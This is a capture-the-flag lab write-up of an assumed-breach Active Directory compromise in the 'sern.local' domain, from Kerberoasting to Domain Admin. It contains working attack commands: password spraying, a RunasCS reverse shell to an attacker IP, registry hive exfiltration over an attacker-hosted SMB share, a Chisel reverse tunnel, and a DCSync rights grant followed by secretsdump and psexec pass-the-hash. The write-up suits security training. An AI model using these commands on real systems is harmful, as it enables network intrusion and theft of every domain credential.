---
title: "Messenger"
description: "Assumed-breach AD: Kerberoasting → ACL group abuse → SeBackupPrivilege → PtH → Chisel-tunneled chat app → WriteDacl DCSync to Domain Admin."
date: 2026-11-12
platform: "Windows"
category_label: "Active Directory"
difficulty: "Hard"
lab: "HackSmarter"
tags: [active-directory, kerberoasting, sebackupprivilege, pass-the-hash, chisel, dcsync, writedacl]
---

## Executive Summary

- Starting creds for `kyoma` (`sern.local`) → LDAP/SMB user enum → Kerberoasting `svc_backup` → offline crack with John.
- BloodHound ACL abuse (`AddSelf` to `File Management` group) → read/write on `DEV` and `HR` shares on `FILESRV01` → plaintext `nae` password in `ipython_notebook_config.py`.
- Spray `nae` → Evil-WinRM on `FILESRV01` → `runascs.exe` as `svc_backup` → `SeBackupPrivilege` (`reg save` of `SAM`/`SYSTEM`) → local SAM dump → `moeka` NT hash.
- Pass-the-hash to `MSGSRV01` as `moeka` → `reminders.xls` creds + internal Output Messenger web app on `14123/TCP` (Chisel tunnel) → `braun` creds in `#Helpdesk` chat.
- BloodHound `WriteDacl` on the domain root (`DC=sern,DC=local`) → `impacket-dacledit` DCSync rights → `impacket-secretsdump` → `impacket-psexec` `NT AUTHORITY\SYSTEM` on `DC01` (`root.txt`).

## Setup

An **assumed-breach** lab. Starting credentials:

```txt
Username: kyoma
Password: FutureGadget17
```

![Messenger lab — three hosts and starting creds]({{ '/assets/img/messenger/01-setup.png' | relative_url }})
*The lab: `DC01`, `FILESRV01`, `MSGSRV01` in `sern.local`, with the assumed-breach `kyoma` credentials.*

## Enumeration

Basic enumeration first: an Nmap scan of each host, add the FQDN to the hosts file, and enumerate SMB shares with the given credentials.

### MSGSRV01 — 10.1.230.34

<details markdown="1">
<summary>Full Nmap scan — MSGSRV01</summary>

```text
# Nmap 7.99 scan initiated Thu Nov 12 06:51:07 2026 as: nmap -vvv -p 139,445,3389,5985 -4 -sCV -A -oN nmap-MSGSRV01.txt 10.1.230.34
Nmap scan report for 10.1.230.34
Host is up, received echo-reply ttl 126 (0.29s latency).

PORT     STATE SERVICE       VERSION
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   Target_Name: SERN
|   NetBIOS_Domain_Name: SERN
|   NetBIOS_Computer_Name: MSGSRV01
|   DNS_Domain_Name: sern.local
|   DNS_Computer_Name: MSGSRV01.sern.local
|   Product_Version: 10.0.20348
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0

Host script results:
| smb2-security-mode:
|   3.1.1: Message signing enabled but not required
```
</details>

Build a hosts file with NetExec, then use the given credentials to enumerate shares.

```bash
nxc smb 10.1.230.34 --generate-hosts-file host-filesrv01
```

![nxc generate-hosts-file — MSGSRV01]({{ '/assets/img/messenger/02-hosts-msgsrv.png' | relative_url }})

```bash
nxc smb 10.1.230.34 -u kyoma -p FutureGadget17 --shares
```

![nxc shares — MSGSRV01]({{ '/assets/img/messenger/03-shares-msgsrv.png' | relative_url }})

As this is an OSCP-like machine, I like to enumerate every share.

```bash
smbclient -U kyoma //10.1.230.34/IPC$/
```

![smbclient IPC$ — MSGSRV01]({{ '/assets/img/messenger/04-ipc-msgsrv.png' | relative_url }})

### FILESRV01 — 10.1.129.36

<details markdown="1">
<summary>Full Nmap scan — FILESRV01</summary>

```text
# Nmap 7.99 scan initiated Thu Nov 12 06:53:35 2026 as: nmap -vvv -p 135,445,3389,5985,49669 -Pn -sCV -A -oN nmap-FILESRV01.txt 10.1.129.36
Nmap scan report for 10.1.129.36
Host is up, received user-set (0.31s latency).

PORT      STATE SERVICE       VERSION
135/tcp   open  msrpc         Microsoft Windows RPC
445/tcp   open  microsoft-ds?
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   NetBIOS_Computer_Name: FILESRV01
|   DNS_Computer_Name: FILESRV01.sern.local
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
49669/tcp open  msrpc         Microsoft Windows RPC

Host script results:
| smb2-security-mode:
|   3.1.1: Message signing enabled but not required
```
</details>

```bash
nxc smb 10.1.129.36 --generate-hosts-file host-msgsrv01
```

![nxc generate-hosts-file — FILESRV01]({{ '/assets/img/messenger/05-hosts-filesrv.png' | relative_url }})

```bash
nxc smb 10.1.129.36 -u kyoma -p FutureGadget17 --shares
```

We found two new shares (`DEV`, `HR`) but don't have any permission on them yet.

![nxc shares — FILESRV01, DEV and HR with no access]({{ '/assets/img/messenger/06-shares-filesrv.png' | relative_url }})

### DC01 — 10.1.170.160

<details markdown="1">
<summary>Full Nmap scan — DC01</summary>

```text
# Nmap 7.99 scan initiated Thu Nov 12 07:09:24 2026 as: nmap -vvv -p 53,88,135,139,389,445,464,593,636,3269,3268,3389,5985,9389,... -4 -sCV -A -oN nmap-DC01.txt 10.1.170.160
Nmap scan report for DC01.sern.local (10.1.170.160)
Host is up, received echo-reply ttl 126 (0.29s latency).

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-11-12 12:09:32Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: sern.local)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: sern.local)
3269/tcp  open  tcpwrapped
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
9389/tcp  open  mc-nmf        .NET Message Framing

Host script results:
| smb2-security-mode:
|   3.1.1: Message signing enabled and required
```
</details>

```bash
nxc smb 10.1.170.160 --generate-hosts-file host-dc01
```

![nxc generate-hosts-file — DC01]({{ '/assets/img/messenger/07-hosts-dc01.png' | relative_url }})

![nxc auth — DC01]({{ '/assets/img/messenger/08-dc01-auth.png' | relative_url }})

```bash
nxc smb 10.1.170.160 -u kyoma -p FutureGadget17 --shares
```

![nxc shares — DC01, read on IPC$/NETLOGON/SYSVOL]({{ '/assets/img/messenger/09-shares-dc01.png' | relative_url }})

We have read permission on `IPC$`, `NETLOGON` and `SYSVOL`. Group Policy Preferences passwords sometimes live in `SYSVOL`, found with NetExec's `gpp_password` module.

```bash
nxc smb 10.1.170.160 -u kyoma -p FutureGadget17 -M gpp_password
```

![nxc gpp_password — no creds in SYSVOL]({{ '/assets/img/messenger/10-gpp.png' | relative_url }})

No credentials in `SYSVOL`. Moving on, we build a username list using NetExec.

```bash
nxc smb 10.1.170.160 -u kyoma -p FutureGadget17 --users
```

![nxc --users — domain user list]({{ '/assets/img/messenger/11-users.png' | relative_url }})

![username list extracted]({{ '/assets/img/messenger/12-users2.png' | relative_url }})

## Access as `svc_backup`

Next we enumerate AS-REP-roastable users — none found.

```bash
nxc ldap 10.1.170.160 -u kyoma -p FutureGadget17 --asreproast .
```

![nxc --asreproast — no entries]({{ '/assets/img/messenger/13-asreproast.png' | relative_url }})

Then Kerberoastable users with a similar command.

```bash
nxc ldap 10.1.170.160 -u kyoma -p FutureGadget17 --kerberoasting .
```

We found a Kerberoastable user: `svc_backup`.

![nxc --kerberoasting — svc_backup SPN]({{ '/assets/img/messenger/14-kerberoast.png' | relative_url }})

Save the KRB5TGS hash to a file and crack it with John the Ripper.

![John cracks svc_backup]({{ '/assets/img/messenger/15-john.png' | relative_url }})

Then use the `svc_backup` password on all three machines to enumerate shares.

```bash
nxc smb 10.1.230.34 -u svc_backup -p [redacted] --shares
```

Nothing interesting.

![svc_backup shares — MSGSRV01]({{ '/assets/img/messenger/16-shares-svcbackup-msgsrv.png' | relative_url }})

```bash
nxc smb 10.1.129.36 -u svc_backup -p [redacted] --shares
```

Interesting permissions on FILESRV01, but nothing immediately actionable.

![svc_backup shares — FILESRV01]({{ '/assets/img/messenger/17-shares-svcbackup-filesrv.png' | relative_url }})

```bash
nxc smb 10.1.170.160 -u svc_backup -p [redacted] --shares
```

Same for DC01.

![svc_backup shares — DC01]({{ '/assets/img/messenger/18-shares-svcbackup-dc01.png' | relative_url }})

## Access as `nae`

Next, BloodHound enumeration.

![bloodhound-python collection]({{ '/assets/img/messenger/19-bloodhound-collect.png' | relative_url }})

The `svc_backup` user has `AddSelf` on the **File Management** group.

![BloodHound — svc_backup AddSelf → File Management]({{ '/assets/img/messenger/20-bloodhound-addself.png' | relative_url }})

```bash
net rpc group addmem "File Management" "svc_backup" -U "sern.local"/"svc_backup"%[redacted] -S "sern.local"
```

![net rpc group addmem]({{ '/assets/img/messenger/21-addmem.png' | relative_url }})

Now a member of File Management, we re-enumerate shares on FILESRV01 — read **and** write on both `DEV` and `HR`.

![nxc shares — read/write on DEV and HR]({{ '/assets/img/messenger/22-shares-filemanagement.png' | relative_url }})

Using `impacket-smbclient`, we enumerate and download all files from both shares.

![smbclient tree — DEV and HR contents]({{ '/assets/img/messenger/23-share-listing.png' | relative_url }})

![smbclient mget — downloading all files]({{ '/assets/img/messenger/24-download-files.png' | relative_url }})

Once downloaded, `grep` for `password` across the directory — and we find one in `ipython_notebook_config.py`.

![grep -r password → ipython_notebook_config.py]({{ '/assets/img/messenger/25-grep-password.png' | relative_url }})

<details markdown="1">
<summary>ipython_notebook_config.py</summary>

```py
c = get_config()

import os
import base64
from IPython.lib import passwd

password = "[redacted]"

# set the configurable to the hashed/salted value:
c.NotebookApp.password = passwd(password)

# Option 1. cleartext password to the terminal
print
print "Using password: %s" % password
print

# Option 2. write this to a private read-only file
from IPython.config import Application
security_dir = Application.instance().profile_dir.security_dir

fname = os.path.join(security_dir, 'notebook_passwd')
with open(fname, 'w') as f:
    f.write(password)

import stat
os.chmod(fname, stat.S_IRUSR|stat.S_IWUSR)

print
print "Wrote password to private file: %s" % fname
print
```

No username is tied to that password, so we spray it across all users and IPs.
</details>

![password spray setup — cat ips]({{ '/assets/img/messenger/26-ips.png' | relative_url }})

The password belongs to `nae`, and it works on every machine.

![spray hit — nae valid]({{ '/assets/img/messenger/27-spray-nae.png' | relative_url }})

Spraying across protocols too, we get a hit on FILESRV01's WinRM.

![winrm spray hit — nae Pwn3d on FILESRV01]({{ '/assets/img/messenger/28-nae-winrm.png' | relative_url }})

Then remote access with `evil-winrm`, and start enumerating for privilege escalation.

```bash
whoami /priv
```

![Evil-WinRM nae — whoami /priv]({{ '/assets/img/messenger/29-winrm-nae-priv.png' | relative_url }})

```bash
whoami /all
```

![nae — whoami /all]({{ '/assets/img/messenger/30-whoami-all-nae.png' | relative_url }})

A `tree` of `\Users` shows an `svc_backup` profile present on the host.

![tree \Users — svc_backup profile present]({{ '/assets/img/messenger/31-tree-users.png' | relative_url }})

## Access as `braun`

Uploaded winPEAS and PowerUp.ps1 to look for escalation paths.

![upload winPEAS]({{ '/assets/img/messenger/32-winpeas-upload.png' | relative_url }})

![run winPEAS]({{ '/assets/img/messenger/33-winpeas-run.png' | relative_url }})

Nothing interesting from winPEAS or PowerUp. But recall the `svc_backup` profile in `\Users` — meaning that account has logged on here. We can use `RunasCS.exe` to get a shell as `svc_backup`.

![\Users shows svc_backup directory]({{ '/assets/img/messenger/34-svcbackup-profile.png' | relative_url }})

Upload the `runascs` binary and spawn a shell as `svc_backup`:

```bash
./runascs.exe svc_backup [redacted] -d sern.local -r 10.200.119.255:3389 cmd.exe --bypass-uac
```

![RunasCS → svc_backup]({{ '/assets/img/messenger/35-runascs.png' | relative_url }})

And a shell lands on our listener.

![penelope listener — svc_backup shell]({{ '/assets/img/messenger/36-svcbackup-shell.png' | relative_url }})

Enumerate `svc_backup`'s privileges.

![svc_backup — whoami /priv, SeBackupPrivilege]({{ '/assets/img/messenger/37-svcbackup-priv.png' | relative_url }})

<div class="callout" markdown="1">
With `SeBackupPrivilege` we can back up the `SAM` and `SYSTEM` hives. Even though it shows **Disabled** in `whoami /priv`, the privilege is present in the token and backup-aware utilities (like `reg save`) enable it programmatically at runtime, allowing read access to the protected `HKLM\SAM` and `HKLM\SYSTEM` registry hives.
</div>

```bash
reg save HKLM\SAM sam.save
reg save HKLM\SYSTEM system.save
```

![reg save SAM and SYSTEM]({{ '/assets/img/messenger/38-reg-save.png' | relative_url }})

To exfil the hives, host an `impacket-smbserver` on the attacker machine:

```bash
impacket-smbserver -smb2support test $(pwd) -username test -password test
```

![impacket-smbserver]({{ '/assets/img/messenger/39-smbserver.png' | relative_url }})

Then on the `svc_backup` shell, map it:

```bash
net use z: \\<attacker-ip>\test /user:test pass
```

![net use z:]({{ '/assets/img/messenger/40-netuse.png' | relative_url }})

And copy the hive files over.

![copy hives to z:]({{ '/assets/img/messenger/41-copy-hives.png' | relative_url }})

Now dump local SAM hashes.

```bash
impacket-secretsdump -sam sam.save -system system.save LOCAL
```

![impacket-secretsdump LOCAL — moeka hash]({{ '/assets/img/messenger/42-secretsdump-sam.png' | relative_url }})

From the local SAM dump we get `moeka`'s NT hash, and spray it across all machines and protocols.

```bash
nxc smb ips -u moeka -H [redacted]
```

![PtH spray — moeka over SMB]({{ '/assets/img/messenger/43-pth-moeka-smb.png' | relative_url }})

On MSGSRV01 we have remote access.

```bash
nxc winrm ips -u moeka -H [redacted]
```

![PtH spray — moeka over WinRM on MSGSRV01]({{ '/assets/img/messenger/44-pth-moeka-winrm.png' | relative_url }})

Connect to MSGSRV01 with `evil-winrm` (pass-the-hash).

![Evil-WinRM — moeka on MSGSRV01]({{ '/assets/img/messenger/45-winrm-moeka.png' | relative_url }})

Enumerate privileges and groups.

```bash
whoami /priv
```

![moeka — whoami /priv]({{ '/assets/img/messenger/46-whoami-priv-moeka.png' | relative_url }})

```bash
whoami /groups
```

![moeka — whoami /groups]({{ '/assets/img/messenger/47-whoami-groups-moeka.png' | relative_url }})

An Excel file sits on the user's Desktop — download it.

![tree moeka — reminders.xls on Desktop]({{ '/assets/img/messenger/48-tree-moeka.png' | relative_url }})

![download reminders.xls]({{ '/assets/img/messenger/49-download-xls.png' | relative_url }})

Two sets of credentials with descriptions.

![reminders.xls — My Credentials]({{ '/assets/img/messenger/50-reminders-xls.png' | relative_url }})

Moeka's password works on SMB.

![spray — moeka password works on SMB]({{ '/assets/img/messenger/51-spray-moeka-pw.png' | relative_url }})

The other password didn't lead anywhere. Back to the Excel file: the description for `moeka` said *"computer and chat"*, so we look for an internal web app listening.

```bash
netstat -ano
```

Many `14xxx` ports listening internally.

![netstat -ano — 14118-14135 listening]({{ '/assets/img/messenger/52-netstat.png' | relative_url }})

In `\Program Files` there's an **Output Messenger Server** directory we can't access.

![ls Program Files — Output Messenger Server]({{ '/assets/img/messenger/53-program-files.png' | relative_url }})

A quick search tells us which Output Messenger service runs on which port — we're most interested in `14123/TCP` (the web server for browser clients).

![Output Messenger port reference]({{ '/assets/img/messenger/54-om-ports.png' | relative_url }})

Forward that port back to our machine with Chisel. Upload the Chisel binary:

![upload chisel]({{ '/assets/img/messenger/55-chisel-upload.png' | relative_url }})

Host a Chisel server on the attacker machine:

```bash
chisel server -p 8000 --reverse
```

![chisel server --reverse]({{ '/assets/img/messenger/56-chisel-server.png' | relative_url }})

Connect back from moeka's shell:

```bash
./chisel.exe client <attacker-ip>:8000 R:14123:127.0.0.1:14123
```

![chisel client — connected]({{ '/assets/img/messenger/57-chisel-client.png' | relative_url }})

Confirm the port is now open locally:

```bash
ss -lntp
```

![ss -lntp — 14123 via chisel]({{ '/assets/img/messenger/58-ss-check.png' | relative_url }})

Browse to `http://127.0.0.1:14123/` …

![Output Messenger sign-in page]({{ '/assets/img/messenger/59-om-login.png' | relative_url }})

… and log in with the `moeka : [redacted]` credentials from the Excel file.

![Output Messenger — logged in as moeka]({{ '/assets/img/messenger/60-om-loggedin.png' | relative_url }})

On the right there's a `#Helpdesk` chatroom. Opening it, the chat reveals Braun's credentials.

![#Helpdesk chat — Braun credentials]({{ '/assets/img/messenger/61-helpdesk-chat.png' | relative_url }})

Spray that password across all machines over SMB and WinRM.

```bash
nxc smb ips -u braun -p [redacted]
```

![spray braun — SMB]({{ '/assets/img/messenger/62-spray-braun-smb.png' | relative_url }})

```bash
nxc winrm ips -u braun -p [redacted]
```

The credentials don't work for WinRM.

![spray braun — WinRM]({{ '/assets/img/messenger/63-spray-braun-winrm.png' | relative_url }})

## Access as `administrator`

Back in BloodHound, `braun` holds `WriteDacl` **directly on the domain root object** (`SERN.LOCAL` / `DC=sern,DC=local`) — not on the `DC01` computer account.

![BloodHound — braun WriteDacl on SERN.LOCAL]({{ '/assets/img/messenger/64-bloodhound-writedacl.png' | relative_url }})

<div class="callout" markdown="1">
Modifying the domain object's DACL to grant `DS-Replication-Get-Changes-All` (DCSync rights) lets `braun` replicate directory secrets from `DC01` via DRSUAPI — i.e. pull password hashes for any account, including `Administrator` and `krbtgt`.
</div>

Using `impacket-dacledit`, grant ourselves DCSync rights.

```bash
impacket-dacledit -action 'write' -rights 'DCSync' -principal 'braun' -target 'dc01.sern.local' 'sern.local'/'braun':[redacted]
```

![dacledit — fails against hostname target]({{ '/assets/img/messenger/65-dacledit-fail.png' | relative_url }})

It fails: `-target` wants an LDAP Distinguished Name, not the DC hostname. For `sern.local` the domain root DN is `DC=sern,DC=local`. Re-run with `-target-dn`:

```bash
impacket-dacledit -action 'write' -rights 'DCSync' -principal 'braun' -target-dn 'DC=sern,DC=local' 'sern.local'/'braun':[redacted]
```

![dacledit — DACL modified successfully]({{ '/assets/img/messenger/66-dacledit-success.png' | relative_url }})

Now pull the hashes with `impacket-secretsdump`.

```bash
impacket-secretsdump 'sern.local'/'braun':'[redacted]'@'10.1.170.160'
```

![impacket-secretsdump — domain hashes via DCSync]({{ '/assets/img/messenger/67-secretsdump-domain.png' | relative_url }})

Then `impacket-psexec` for a shell as Administrator (pass-the-hash).

```bash
impacket-psexec 'sern.local'/'administrator'@'10.1.170.160' -hashes :[redacted]
```

![impacket-psexec — NT AUTHORITY\SYSTEM on DC01]({{ '/assets/img/messenger/68-psexec-admin.png' | relative_url }})

And `root.txt` sits on the Administrator desktop.

![root.txt on Administrator desktop]({{ '/assets/img/messenger/69-root-flag.png' | relative_url }})
